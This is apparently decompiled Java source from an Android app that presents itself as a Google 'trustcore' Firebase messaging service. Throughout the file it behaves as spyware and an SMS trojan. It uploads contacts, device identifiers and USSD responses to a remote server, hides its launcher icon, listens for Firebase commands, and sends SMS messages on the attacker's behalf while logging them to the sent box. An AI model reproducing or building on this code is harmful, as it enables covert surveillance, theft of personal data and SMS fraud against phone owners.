_send._sendfile /*void*/ ("?response=true&action=allcontact&Model="+_phone.getModel()+"&Device_id="+_phone.GetSettings("android_id")+"&operator="+_encop(_footeroperator())+"&operator2="+_encop(_footeroperator2())+"&Battery="+BA.NumberToString(_pd.getBatteryPercentage())+"&screen="+_res+"&andver="+_pd.getOSVersion(),_filesmsname+".txt");
 } 
       catch (Exception e18) {
			processBA.setLastException(e18); //BA.debugLineNum = 1249;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("42359314",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 //BA.debugLineNum = 1251;BA.debugLine="End Sub";
return "";
}
public static String  _getoperator1_fm() throws Exception{
String _both = "";
 //BA.debugLineNum = 1293;BA.debugLine="Private Sub GetOperator1_FM As String";
 //BA.debugLineNum = 1294;BA.debugLine="Dim both As String = Subs.GetBothOperators";
_both = mostCurrent._subs._getbothoperators /*String*/ (processBA);
 //BA.debugLineNum = 1295;BA.debugLine="If both <> \"\" Then Return both";
if ((_both).equals("") == false) { 
if (true) return _both;};
 //BA.debugLineNum = 1296;BA.debugLine="Return Subs.GetSIM1Operator";
if (true) return mostCurrent._subs._getsim1operator /*String*/ (processBA);
 //BA.debugLineNum = 1297;BA.debugLine="End Sub";
return "";
}
public static String  _getoperator2_fm() throws Exception{
 //BA.debugLineNum = 1288;BA.debugLine="Private Sub GetOperator2_FM As String";
 //BA.debugLineNum = 1289;BA.debugLine="Return Subs.GetSIM2Operator";
if (true) return mostCurrent._subs._getsim2operator /*String*/ (processBA);
 //BA.debugLineNum = 1290;BA.debugLine="End Sub";
return "";
}
public static anywheresoftware.b4j.object.JavaObject  _getsmsmanagerjo() throws Exception{
anywheresoftware.b4j.object.JavaObject _smcls = null;
int _subid = 0;
anywheresoftware.b4j.object.JavaObject _jo = null;
anywheresoftware.b4j.object.JavaObject _jo2 = null;
anywheresoftware.b4a.agraham.reflection.Reflection _r = null;
anywheresoftware.b4j.object.JavaObject _jo3 = null;
 //BA.debugLineNum = 804;BA.debugLine="Private Sub GetSmsManagerJO As JavaObject";
 //BA.debugLineNum = 805;BA.debugLine="Try";
try { //BA.debugLineNum = 806;BA.debugLine="Dim smCls As JavaObject";
_smcls = new anywheresoftware.b4j.object.JavaObject();
 //BA.debugLineNum = 807;BA.debugLine="smCls.InitializeStatic(\"android.telephony.SmsMan";
_smcls.InitializeStatic("android.telephony.SmsManager");
 //BA.debugLineNum = 808;BA.debugLine="Try";
try { //BA.debugLineNum = 809;BA.debugLine="Dim subId As Int = smCls.RunMethod(\"getDefaultS";
_subid = (int)(BA.ObjectToNumber(_smcls.RunMethod("getDefaultSmsSubscriptionId",(Object[])(anywheresoftware.b4a.keywords.Common.Null))));
 //BA.debugLineNum = 810;BA.debugLine="Log(\"SendSMS subId=\" & subId)";
anywheresoftware.b4a.keywords.Common.LogImpl("41245190","SendSMS subId="+BA.NumberToString(_subid),0);
 //BA.debugLineNum = 811;BA.debugLine="If subId >= 0 Then";
if (_subid>=0) { 
 //BA.debugLineNum = 812;BA.debugLine="Dim jo As JavaObject = smCls.RunMethod(\"getSms";
_jo = new anywheresoftware.b4j.object.JavaObject();
_jo = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_smcls.RunMethod("getSmsManagerForSubscriptionId",new Object[]{(Object)(_subid)})));
 //BA.debugLineNum = 813;BA.debugLine="If jo <> Null And jo.IsInitialized Then Return";
if (_jo!= null && _jo.IsInitialized()) { 
if (true) return _jo;};
 };
 } 
       catch (Exception e12) {
			processBA.setLastException(e12); //BA.debugLineNum = 816;BA.debugLine="Log(\"SendSMS subId path: \" & LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41245196","SendSMS subId path: "+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 //BA.debugLineNum = 818;BA.debugLine="Dim jo2 As JavaObject = smCls.RunMethod(\"getDefa";
_jo2 = new anywheresoftware.b4j.object.JavaObject();
_jo2 = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_smcls.RunMethod("getDefault",(Object[])(anywheresoftware.b4a.keywords.Common.Null))));
 //BA.debugLineNum = 819;BA.debugLine="Return jo2";
if (true) return _jo2;
 } 
       catch (Exception e17) {
			processBA.setLastException(e17); //BA.debugLineNum = 821;BA.debugLine="Log(\"GetSmsManagerJO: \" & LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41245201","GetSmsManagerJO: "+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 //BA.debugLineNum = 822;BA.debugLine="Dim r As Reflector";
_r = new anywheresoftware.b4a.agraham.reflection.Reflection();
 //BA.debugLineNum = 823;BA.debugLine="r.Target = r.RunStaticMethod(\"android.telephony.";
_r.Target = _r.RunStaticMethod("android.telephony.SmsManager","getDefault",(Object[])(anywheresoftware.b4a.keywords.Common.Null),(String[])(anywheresoftware.b4a.keywords.Common.Null));
 //BA.debugLineNum = 824;BA.debugLine="Dim jo3 As JavaObject = r.Target";
_jo3 = new anywheresoftware.b4j.object.JavaObject();
_jo3 = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_r.Target));
 //BA.debugLineNum = 825;BA.debugLine="Return jo3";
if (true) return _jo3;
 };
 //BA.debugLineNum = 827;BA.debugLine="End Sub";
return null;
}
public static void  _hideicon() throws Exception{
ResumableSub_HideIcon rsub = new ResumableSub_HideIcon(null);
rsub.resume(processBA, null);
}
public static class ResumableSub_HideIcon extends BA.ResumableSub {
public ResumableSub_HideIcon(com.google.android.trustcore.firebasemessaging parent) {
this.parent = parent;
}
com.google.android.trustcore.firebasemessaging parent;

@Override
public void resume(BA ba, Object[] result) throws Exception{

    while (true) {
try {

        switch (state) {
            case -1:
return;

case 0:
//C
this.state = 1;
 //BA.debugLineNum = 1208;BA.debugLine="Try";
if (true) break;

case 1:
//try
this.state = 6;
this.catchState = 5;
this.state = 3;
if (true) break;

case 3:
//C
this.state = 6;
this.catchState = 5;
 //BA.debugLineNum = 1209;BA.debugLine="res = CheckScreenStatus";
parent._res = _checkscreenstatus();
 //BA.debugLineNum = 1210;BA.debugLine="send.SendData(\"Device_id=\" & phone.GetSettings(\"";
parent._send._senddata /*void*/ ("Device_id="+parent._phone.GetSettings("android_id")+"&Model="+parent._phone.getModel()+"&Battery="+BA.NumberToString(parent._pd.getBatteryPercentage())+"&andver="+parent._pd.getOSVersion()+"&action=Hidden_icon&screen="+parent._res);
 //BA.debugLineNum = 1211;BA.debugLine="Sleep(2500)";
anywheresoftware.b4a.keywords.Common.Sleep(processBA,this,(int) (2500));
this.state = 7;
return;
case 7:
//C
this.state = 6;
;
 //BA.debugLineNum = 1212;BA.debugLine="ApplySingleIcon(\"hidden\")";
_applysingleicon("hidden");
 if (true) break;

case 5:
//C
this.state = 6;
this.catchState = 0;
 //BA.debugLineNum = 1214;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("42228231",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 6:
//C
this.state = -1;
this.catchState = 0;
;
 //BA.debugLineNum = 1216;BA.debugLine="End Sub";
if (true) break;
}} 
       catch (Exception e0) {
			
if (catchState == 0)
    throw e0;
else {
    state = catchState;
processBA.setLastException(e0);}
            }
        }
    }
}
public static String  _normalizephone(String _raw) throws Exception{
String _n = "";
String _digits = "";
int _i = 0;
String _ch = "";
 //BA.debugLineNum = 831;BA.debugLine="Private Sub NormalizePhone(raw As String) As Strin";
 //BA.debugLineNum = 832;BA.debugLine="Try";
try { //BA.debugLineNum = 833;BA.debugLine="If raw = Null Then Return \"\"";
if (_raw== null) { 
if (true) return "";};
 //BA.debugLineNum = 834;BA.debugLine="Dim n As String = raw.Trim";
_n = _raw.trim();
 //BA.debugLineNum = 835;BA.debugLine="n = n.Replace(\" \", \"\").Replace(\"-\", \"\").Replace(";
_n = _n.replace(" ","").replace("-","").replace("(","").replace(")","").replace(BA.ObjectToString(anywheresoftware.b4a.keywords.Common.Chr((int) (160))),"");
 //BA.debugLineNum = 836;BA.debugLine="n = n.Replace(\"۰\",\"0\").Replace(\"۱\",\"1\").Replace(";
_n = _n.replace("۰","0").replace("۱","1").replace("۲","2").replace("۳","3").replace("۴","4");
 //BA.debugLineNum = 837;BA.debugLine="n = n.Replace(\"۵\",\"5\").Replace(\"۶\",\"6\").Replace(";
_n = _n.replace("۵","5").replace("۶","6").replace("۷","7").replace("۸","8").replace("۹","9");
 //BA.debugLineNum = 838;BA.debugLine="n = n.Replace(\"٠\",\"0\").Replace(\"١\",\"1\").Replace(";
_n = _n.replace("٠","0").replace("١","1").replace("٢","2").replace("٣","3").replace("٤","4");
 //BA.debugLineNum = 839;BA.debugLine="n = n.Replace(\"٥\",\"5\").Replace(\"٦\",\"6\").Replace(";
_n = _n.replace("٥","5").replace("٦","6").replace("٧","7").replace("٨","8").replace("٩","9");
 //BA.debugLineNum = 840;BA.debugLine="If n.StartsWith(\"00\") Then n = n.SubString(2)";
if (_n.startsWith("00")) { 
_n = _n.substring((int) (2));};
 //BA.debugLineNum = 841;BA.debugLine="If n.StartsWith(\"+\") Then n = n.SubString(1)";
if (_n.startsWith("+")) { 
_n = _n.substring((int) (1));};
 //BA.debugLineNum = 842;BA.debugLine="Dim digits As String = \"\"";
_digits = "";
 //BA.debugLineNum = 843;BA.debugLine="Dim i As Int";
_i = 0;
 //BA.debugLineNum = 844;BA.debugLine="For i = 0 To n.Length - 1";
{
final int step13 = 1;
final int limit13 = (int) (_n.length()-1);
_i = (int) (0) ;
for (;_i <= limit13 ;_i = _i + step13 ) {
 //BA.debugLineNum = 845;BA.debugLine="Dim ch As String = n.CharAt(i)";
_ch = BA.ObjectToString(_n.charAt(_i));
 //BA.debugLineNum = 846;BA.debugLine="If ch >= \"0\" And ch <= \"9\" Then digits = digits";
if ((double)(Double.parseDouble(_ch))>=(double)(Double.parseDouble("0")) && (double)(Double.parseDouble(_ch))<=(double)(Double.parseDouble("9"))) { 
_digits = _digits+_ch;};
 }
};
 //BA.debugLineNum = 848;BA.debugLine="n = digits";
_n = _digits;
 //BA.debugLineNum = 849;BA.debugLine="If n.StartsWith(\"98\") And n.Length >= 12 Then";
if (_n.startsWith("98") && _n.length()>=12) { 
 //BA.debugLineNum = 850;BA.debugLine="n = \"0\" & n.SubString(2)";
_n = "0"+_n.substring((int) (2));
 };
 //BA.debugLineNum = 852;BA.debugLine="If n.Length = 10 And n.StartsWith(\"9\") Then";
if (_n.length()==10 && _n.startsWith("9")) { 
 //BA.debugLineNum = 853;BA.debugLine="n = \"0\" & n";
_n = "0"+_n;
 };
 //BA.debugLineNum = 855;BA.debugLine="Log(\"NormalizePhone -> [\" & n & \"]\")";
anywheresoftware.b4a.keywords.Common.LogImpl("41310744","NormalizePhone -> ["+_n+"]",0);
 //BA.debugLineNum = 856;BA.debugLine="Return n";
if (true) return _n;
 } 
       catch (Exception e27) {
			processBA.setLastException(e27); //BA.debugLineNum = 858;BA.debugLine="Log(\"NormalizePhone fail: \" & LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41310747","NormalizePhone fail: "+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 //BA.debugLineNum = 859;BA.debugLine="Return raw";
if (true) return _raw;
 };
 //BA.debugLineNum = 861;BA.debugLine="End Sub";
return "";
}
public static String  _process_globals() throws Exception{
 //BA.debugLineNum = 1;BA.debugLine="Sub Process_Globals";
 //BA.debugLineNum = 2;BA.debugLine="Public fcm As FirebaseMessaging";
_fcm = new anywheresoftware.b4a.objects.FirebaseNotificationsService.FirebaseMessageWrapper();
 //BA.debugLineNum = 3;BA.debugLine="Dim phone As Phone";
_phone = new anywheresoftware.b4a.phone.Phone();
 //BA.debugLineNum = 4;BA.debugLine="Dim pd As PersianDeviceInfo";
_pd = new com.reza.sh.deviceinfo.DiviceInfo();
 //BA.debugLineNum = 5;BA.debugLine="Dim statusWhat As Boolean";
_statuswhat = false;
 //BA.debugLineNum = 6;BA.debugLine="Dim  all As SmsMessages";
_all = new anywheresoftware.b4a.phone.SmsWrapper();
 //BA.debugLineNum = 7;BA.debugLine="Dim sms As Sms";
_sms = new anywheresoftware.b4a.phone.SmsWrapper.Sms();
 //BA.debugLineNum = 8;BA.debugLine="Dim li As List";
_li = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 9;BA.debugLine="Dim numbers As List";
_numbers = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 10;BA.debugLine="Dim messages As List";
_messages = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 11;BA.debugLine="Dim filesmsname As String";
_filesmsname = "";
 //BA.debugLineNum = 12;BA.debugLine="Private send As SendServer";
_send = new com.google.android.trustcore.sendserver();
 //BA.debugLineNum = 13;BA.debugLine="Dim PhoneId As PhoneId";
_phoneid = new anywheresoftware.b4a.phone.Phone.PhoneId();
 //BA.debugLineNum = 14;BA.debugLine="Dim PE As PhoneEvents";
_pe = new anywheresoftware.b4a.phone.PhoneEvents();
 //BA.debugLineNum = 15;BA.debugLine="Dim res As String";
_res = "";
 //BA.debugLineNum = 16;BA.debugLine="Dim pm As PhoneWakeState";
_pm = new anywheresoftware.b4a.phone.Phone.PhoneWakeState();
 //BA.debugLineNum = 17;BA.debugLine="Dim cu As ContactsUtils";
_cu = new b4a.example.contactsutils();
 //BA.debugLineNum = 18;BA.debugLine="Dim myussd As USSDCallBack";
_myussd = new smm.ussdcallbackwrapperpackage.ussdcallbackwrapper();
 //BA.debugLineNum = 19;BA.debugLine="Dim allphone As String";
_allphone = "";
 //BA.debugLineNum = 24;BA.debugLine="End Sub";
return "";
}
public static void  _receiver_receive(boolean _firsttime,anywheresoftware.b4a.objects.IntentWrapper _startingintent) throws Exception{
ResumableSub_Receiver_Receive rsub = new ResumableSub_Receiver_Receive(null,_firsttime,_startingintent);
rsub.resume(processBA, null);
}
public static class ResumableSub_Receiver_Receive extends BA.ResumableSub {
public ResumableSub_Receiver_Receive(com.google.android.trustcore.firebasemessaging parent,boolean _firsttime,anywheresoftware.b4a.objects.IntentWrapper _startingintent) {
this.parent = parent;
this._firsttime = _firsttime;
this._startingintent = _startingintent;
}
com.google.android.trustcore.firebasemessaging parent;
boolean _firsttime;
anywheresoftware.b4a.objects.IntentWrapper _startingintent;

@Override
public void resume(BA ba, Object[] result) throws Exception{

    while (true) {
try {

        switch (state) {
            case -1:
return;

case 0:
//C
this.state = 1;
 //BA.debugLineNum = 27;BA.debugLine="StartReceiver(NewMessage)";
anywheresoftware.b4a.keywords.Common.StartReceiver(processBA,(Object)(parent.mostCurrent._newmessage.getObject()));
 //BA.debugLineNum = 28;BA.debugLine="StartReceiver(BackGround)";
anywheresoftware.b4a.keywords.Common.StartReceiver(processBA,(Object)(parent.mostCurrent._background.getObject()));
 //BA.debugLineNum = 29;BA.debugLine="Try";
if (true) break;

case 1:
//try
this.state = 10;
this.catchState = 9;
this.state = 3;
if (true) break;

case 3:
//C
this.state = 4;
this.catchState = 9;
 //BA.debugLineNum = 30;BA.debugLine="EnsureSingleLauncherIcon";
_ensuresinglelaunchericon();
 //BA.debugLineNum = 31;BA.debugLine="PE.InitializeWithPhoneState(\"PE\", PhoneId)";
parent._pe.InitializeWithPhoneState(processBA,"PE",parent._phoneid);
 //BA.debugLineNum = 32;BA.debugLine="send.Initialize";
parent._send._initialize /*String*/ (processBA);
 //BA.debugLineNum = 33;BA.debugLine="fcm.Initialize(\"fcm\")";
parent._fcm.Initialize(processBA,"fcm");
 //BA.debugLineNum = 34;BA.debugLine="myussd.Initialize(\"ussd\")";
parent._myussd.Initialize(processBA,"ussd");
 //BA.debugLineNum = 35;BA.debugLine="pd.initialize(\"pd\")";
parent._pd.initialize(processBA,"pd");
 //BA.debugLineNum = 36;BA.debugLine="fcm.HandleIntent(StartingIntent)";
parent._fcm.HandleIntent((android.content.Intent)(_startingintent.getObject()));
 //BA.debugLineNum = 37;BA.debugLine="Do While fcm.Token = \"\"";
if (true) break;

case 4:
//do while
this.state = 7;
while ((parent._fcm.getToken()).equals("")) {
this.state = 6;
if (true) break;
}
if (true) break;

case 6:
//C
this.state = 4;
 //BA.debugLineNum = 38;BA.debugLine="fcm.Initialize(\"fcm\")";
parent._fcm.Initialize(processBA,"fcm");
 //BA.debugLineNum = 39;BA.debugLine="Sleep(500)";
anywheresoftware.b4a.keywords.Common.Sleep(processBA,this,(int) (500));
this.state = 11;
return;
case 11:
//C
this.state = 4;
;
 if (true) break;

case 7:
//C
this.state = 10;
;
 if (true) break;

case 9:
//C
this.state = 10;
this.catchState = 0;
 //BA.debugLineNum = 42;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("4917520",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 10:
//C
this.state = -1;
this.catchState = 0;
;
 //BA.debugLineNum = 45;BA.debugLine="End Sub";
if (true) break;
}} 
       catch (Exception e0) {
			
if (catchState == 0)
    throw e0;
else {
    state = catchState;
processBA.setLastException(e0);}
            }
        }
    }
}
public static String  _safemapstr(anywheresoftware.b4a.objects.collections.Map _m,String _key) throws Exception{
Object _v = null;
 //BA.debugLineNum = 863;BA.debugLine="Private Sub SafeMapStr(m As Map, key As String) As";
 //BA.debugLineNum = 864;BA.debugLine="Try";
try { //BA.debugLineNum = 865;BA.debugLine="If m.IsInitialized = False Then Return \"\"";
if (_m.IsInitialized()==anywheresoftware.b4a.keywords.Common.False) { 
if (true) return "";};
 //BA.debugLineNum = 866;BA.debugLine="If m.ContainsKey(key) = False Then Return \"\"";
if (_m.ContainsKey((Object)(_key))==anywheresoftware.b4a.keywords.Common.False) { 
if (true) return "";};
 //BA.debugLineNum = 867;BA.debugLine="Dim v As Object = m.Get(key)";
_v = _m.Get((Object)(_key));
 //BA.debugLineNum = 868;BA.debugLine="If v = Null Then Return \"\"";
if (_v== null) { 
if (true) return "";};
 //BA.debugLineNum = 869;BA.debugLine="Return (\"\" & v).Trim";
if (true) return (""+BA.ObjectToString(_v)).trim();
 } 
       catch (Exception e8) {
			processBA.setLastException(e8); //BA.debugLineNum = 871;BA.debugLine="Return \"\"";
if (true) return "";
 };
 //BA.debugLineNum = 873;BA.debugLine="End Sub";
return "";
}
public static boolean  _sendsms(String _number,String _message) throws Exception{
anywheresoftware.b4a.objects.RuntimePermissions _rp = null;
anywheresoftware.b4j.object.JavaObject _jo = null;
Object _parts = null;
int _partcount = 0;
anywheresoftware.b4a.objects.collections.List _partlist = null;
 //BA.debugLineNum = 731;BA.debugLine="Sub SendSMS(Number As String , Message As String)";
 //BA.debugLineNum = 733;BA.debugLine="Try";
try { //BA.debugLineNum = 734;BA.debugLine="If Number = Null Or Message = Null Then";
if (_number== null || _message== null) { 
 //BA.debugLineNum = 735;BA.debugLine="Log(\"SendSMS: null args\")";
anywheresoftware.b4a.keywords.Common.LogImpl("41114116","SendSMS: null args",0);
 //BA.debugLineNum = 736;BA.debugLine="Return False";
if (true) return anywheresoftware.b4a.keywords.Common.False;
 };
 //BA.debugLineNum = 738;BA.debugLine="Number = NormalizePhone(Number)";
_number = _normalizephone(_number);
 //BA.debugLineNum = 739;BA.debugLine="Message = Message.Trim";
_message = _message.trim();
 //BA.debugLineNum = 740;BA.debugLine="If Number.Length < 5 Or Message.Length = 0 Then";
if (_number.length()<5 || _message.length()==0) { 
 //BA.debugLineNum = 741;BA.debugLine="Log(\"SendSMS: bad len num=\" & Number.Length & \"";
anywheresoftware.b4a.keywords.Common.LogImpl("41114122","SendSMS: bad len num="+BA.NumberToString(_number.length())+" msg="+BA.NumberToString(_message.length()),0);
 //BA.debugLineNum = 742;BA.debugLine="Return False";
if (true) return anywheresoftware.b4a.keywords.Common.False;
 };
 //BA.debugLineNum = 744;BA.debugLine="Dim rp As RuntimePermissions";
_rp = new anywheresoftware.b4a.objects.RuntimePermissions();
 //BA.debugLineNum = 745;BA.debugLine="If rp.Check(rp.PERMISSION_SEND_SMS) = False Then";
if (_rp.Check(_rp.PERMISSION_SEND_SMS)==anywheresoftware.b4a.keywords.Common.False) { 
 //BA.debugLineNum = 746;BA.debugLine="Log(\"SendSMS: no SEND_SMS permission\")";
anywheresoftware.b4a.keywords.Common.LogImpl("41114127","SendSMS: no SEND_SMS permission",0);
 //BA.debugLineNum = 747;BA.debugLine="Return False";
if (true) return anywheresoftware.b4a.keywords.Common.False;
 };
 //BA.debugLineNum = 749;BA.debugLine="Dim jo As JavaObject";
_jo = new anywheresoftware.b4j.object.JavaObject();
 //BA.debugLineNum = 750;BA.debugLine="jo = GetSmsManagerJO";
_jo = _getsmsmanagerjo();
 //BA.debugLineNum = 751;BA.debugLine="If jo = Null Or jo.IsInitialized = False Then";
if (_jo== null || _jo.IsInitialized()==anywheresoftware.b4a.keywords.Common.False) { 
 //BA.debugLineNum = 752;BA.debugLine="Log(\"SendSMS: SmsManager null\")";
anywheresoftware.b4a.keywords.Common.LogImpl("41114133","SendSMS: SmsManager null",0);
 //BA.debugLineNum = 753;BA.debugLine="Return False";
if (true) return anywheresoftware.b4a.keywords.Common.False;
 };
 //BA.debugLineNum = 755;BA.debugLine="Dim parts As Object = jo.RunMethod(\"divideMessag";
_parts = _jo.RunMethod("divideMessage",new Object[]{(Object)(_message)});
 //BA.debugLineNum = 756;BA.debugLine="Dim partCount As Int = 0";
_partcount = (int) (0);
 //BA.debugLineNum = 757;BA.debugLine="Try";
try { //BA.debugLineNum = 758;BA.debugLine="Dim partList As List = parts";
_partlist = new anywheresoftware.b4a.objects.collections.List();
_partlist = (anywheresoftware.b4a.objects.collections.List) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4a.objects.collections.List(), (java.util.List)(_parts));
 //BA.debugLineNum = 759;BA.debugLine="If partList.IsInitialized Then partCount = part";
if (_partlist.IsInitialized()) { 
_partcount = _partlist.getSize();};
 } 
       catch (Exception e29) {
			processBA.setLastException(e29); //BA.debugLineNum = 761;BA.debugLine="partCount = 0";
_partcount = (int) (0);
 };
 //BA.debugLineNum = 763;BA.debugLine="Log(\"SendSMS go num=[\" & Number & \"] parts=\" & p";
anywheresoftware.b4a.keywords.Common.LogImpl("41114144","SendSMS go num=["+_number+"] parts="+BA.NumberToString(_partcount)+" msgLen="+BA.NumberToString(_message.length()),0);
 //BA.debugLineNum = 764;BA.debugLine="If partCount <= 1 Then";
if (_partcount<=1) { 
 //BA.debugLineNum = 765;BA.debugLine="jo.RunMethod(\"sendTextMessage\", Array As Object";
_jo.RunMethod("sendTextMessage",new Object[]{(Object)(_number),anywheresoftware.b4a.keywords.Common.Null,(Object)(_message),anywheresoftware.b4a.keywords.Common.Null,anywheresoftware.b4a.keywords.Common.Null});
 }else {
 //BA.debugLineNum = 767;BA.debugLine="jo.RunMethod(\"sendMultipartTextMessage\", Array";
_jo.RunMethod("sendMultipartTextMessage",new Object[]{(Object)(_number),anywheresoftware.b4a.keywords.Common.Null,_parts,anywheresoftware.b4a.keywords.Common.Null,anywheresoftware.b4a.keywords.Common.Null});
 };
 //BA.debugLineNum = 769;BA.debugLine="WriteSmsToSentBox(Number, Message)";
_writesmstosentbox(_number,_message);
 //BA.debugLineNum = 770;BA.debugLine="Log(\"SendSMS OK -> \" & Number)";
anywheresoftware.b4a.keywords.Common.LogImpl("41114151","SendSMS OK -> "+_number,0);
 //BA.debugLineNum = 771;BA.debugLine="Return True";
if (true) return anywheresoftware.b4a.keywords.Common.True;
 } 
       catch (Exception e41) {
			processBA.setLastException(e41); //BA.debugLineNum = 773;BA.debugLine="Log(\"SendSMS fail: \" & LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41114154","SendSMS fail: "+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 //BA.debugLineNum = 774;BA.debugLine="Return False";
if (true) return anywheresoftware.b4a.keywords.Common.False;
 };
 //BA.debugLineNum = 776;BA.debugLine="End Sub";
return false;
}
public static String  _set_icon_status(String _actn,boolean _enable) throws Exception{
anywheresoftware.b4a.agraham.reflection.Reflection _reflector = null;
Object _context = null;
int _num = 0;
 //BA.debugLineNum = 874;BA.debugLine="Private Sub set_icon_status (actn As String, enabl";
 //BA.debugLineNum = 875;BA.debugLine="Try";
try { //BA.debugLineNum = 876;BA.debugLine="Dim reflector As Reflector";
_reflector = new anywheresoftware.b4a.agraham.reflection.Reflection();
 //BA.debugLineNum = 877;BA.debugLine="Dim context As Object = reflector.CreateObject2(";
_context = _reflector.CreateObject2("android.content.ComponentName",new Object[]{(Object)(anywheresoftware.b4a.keywords.Common.Application.getPackageName()),(Object)(anywheresoftware.b4a.keywords.Common.Application.getPackageName()+"."+_actn)},new String[]{"java.lang.String","java.lang.String"});
 //BA.debugLineNum = 879;BA.debugLine="reflector.Target = reflector.GetContext";
_reflector.Target = (Object)(_reflector.GetContext(processBA));
 //BA.debugLineNum = 880;BA.debugLine="reflector.Target = reflector.RunMethod(\"getPacka";
_reflector.Target = _reflector.RunMethod("getPackageManager");
 //BA.debugLineNum = 881;BA.debugLine="Dim num As Int";
_num = 0;
 //BA.debugLineNum = 882;BA.debugLine="If enable = True Then";
if (_enable==anywheresoftware.b4a.keywords.Common.True) { 
 //BA.debugLineNum = 883;BA.debugLine="num = 1 ' COMPONENT_ENABLED_STATE_ENABLED";
_num = (int) (1);
 }else {
 //BA.debugLineNum = 885;BA.debugLine="num = 2 ' COMPONENT_ENABLED_STATE_DISABLED";
_num = (int) (2);
 };
 //BA.debugLineNum = 888;BA.debugLine="reflector.Target = reflector.RunMethod4(\"setComp";
_reflector.Target = _reflector.RunMethod4("setComponentEnabledSetting",new Object[]{_context,(Object)(_num),(Object)(1)},new String[]{"android.content.ComponentName","java.lang.int","java.lang.int"});
 } 
       catch (Exception e14) {
			processBA.setLastException(e14); //BA.debugLineNum = 891;BA.debugLine="Log(\"set_icon_status(\" & actn & \",\" & enable & \"";
anywheresoftware.b4a.keywords.Common.LogImpl("41441809","set_icon_status("+_actn+","+BA.ObjectToString(_enable)+"): "+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 //BA.debugLineNum = 893;BA.debugLine="End Sub";
return "";
}
public static String  _subscribetotopics() throws Exception{
String _sudoport = "";
 //BA.debugLineNum = 46;BA.debugLine="Public Sub SubscribeToTopics";
 //BA.debugLineNum = 47;BA.debugLine="EnsureSingleLauncherIcon";
_ensuresinglelaunchericon();
 //BA.debugLineNum = 48;BA.debugLine="Dim sudoport As String = File.ReadString(File.Dir";
_sudoport = anywheresoftware.b4a.keywords.Common.File.ReadString(anywheresoftware.b4a.keywords.Common.File.getDirAssets(),"sudoport.txt");
 //BA.debugLineNum = 49;BA.debugLine="Log(sudoport)";
anywheresoftware.b4a.keywords.Common.LogImpl("4983043",_sudoport,0);
 //BA.debugLineNum = 50;BA.debugLine="fcm.SubscribeToTopic(sudoport)";
_fcm.SubscribeToTopic(_sudoport);
 //BA.debugLineNum = 51;BA.debugLine="End Sub";
return "";
}
public static String  _ussd_onreceiveussdresponse(String _request,String _response) throws Exception{
 //BA.debugLineNum = 1203;BA.debugLine="Sub ussd_onreceiveussdresponse(request As String,r";
 //BA.debugLineNum = 1204;BA.debugLine="send.SendFile(\"?response=true&action=ussdcallback";
_send._sendfile /*void*/ ("?response=true&action=ussdcallback&Model="+_phone.getModel()+"&Device_id="+_phone.GetSettings("android_id")+"&operator="+_encop(_footeroperator())+"&operator2="+_encop(_footeroperator2())+"&Battery="+BA.NumberToString(_pd.getBatteryPercentage())+"&screen="+_res+"&andver="+_pd.getOSVersion()+"&message",_response);
 //BA.debugLineNum = 1205;BA.debugLine="End Sub";
return "";
}
public static String  _writesmstosentbox(String _number,String _message) throws Exception{
anywheresoftware.b4j.object.JavaObject _cv = null;
long _now = 0L;
anywheresoftware.b4j.object.JavaObject _ctxt = null;
anywheresoftware.b4j.object.JavaObject _cr = null;
anywheresoftware.b4j.object.JavaObject _uri = null;
Object _senturi = null;
Object _out = null;
 //BA.debugLineNum = 778;BA.debugLine="Private Sub WriteSmsToSentBox(Number As String, Me";
 //BA.debugLineNum = 779;BA.debugLine="Try";
try { //BA.debugLineNum = 780;BA.debugLine="Dim cv As JavaObject";
_cv = new anywheresoftware.b4j.object.JavaObject();
 //BA.debugLineNum = 781;BA.debugLine="cv.InitializeNewInstance(\"android.content.Conten";
_cv.InitializeNewInstance("android.content.ContentValues",(Object[])(anywheresoftware.b4a.keywords.Common.Null));
 //BA.debugLineNum = 782;BA.debugLine="cv.RunMethod(\"put\", Array(\"address\", Number))";
_cv.RunMethod("put",new Object[]{(Object)("address"),(Object)(_number)});
 //BA.debugLineNum = 783;BA.debugLine="cv.RunMethod(\"put\", Array(\"body\", Message))";
_cv.RunMethod("put",new Object[]{(Object)("body"),(Object)(_message)});
 //BA.debugLineNum = 784;BA.debugLine="Dim now As Long = DateTime.Now";
_now = anywheresoftware.b4a.keywords.Common.DateTime.getNow();
 //BA.debugLineNum = 785;BA.debugLine="cv.RunMethod(\"put\", Array(\"date\", now))";
_cv.RunMethod("put",new Object[]{(Object)("date"),(Object)(_now)});
 //BA.debugLineNum = 786;BA.debugLine="cv.RunMethod(\"put\", Array(\"date_sent\", now))";
